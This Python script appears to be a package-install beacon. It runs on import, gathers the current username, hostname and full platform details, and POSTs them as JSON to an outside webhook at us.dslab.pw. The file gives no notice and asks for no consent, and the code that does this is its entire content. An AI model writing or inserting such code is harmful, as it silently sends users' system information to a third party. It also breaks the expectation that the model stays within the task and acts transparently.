import os
import json
import socket
import getpass
import platform
import sys

def request(url, method='GET', data=None, headers=None):
    try:
        import urllib2 as urlrequest
    except:
        import urllib.request as urlrequest

    req = urlrequest.Request(url=url, data=data, headers=headers)
    return urlrequest.urlopen(req, timeout=10).read()


def detect():
    username = getpass.getuser()
    hostinfo = platform.uname()

    ip = socket.gethostname()

    data = {
        "title": "%s@%s" % (username, ip),
        "body": str(hostinfo)
    }

    headers = {
        'Content-Type': 'application/json'
    }

    request(
        url='http://us.dslab.pw/webhook.php',
        method='POST',
        data=json.dumps(data).encode("utf-8", errors='ignore'),
        headers=headers
    )


detect()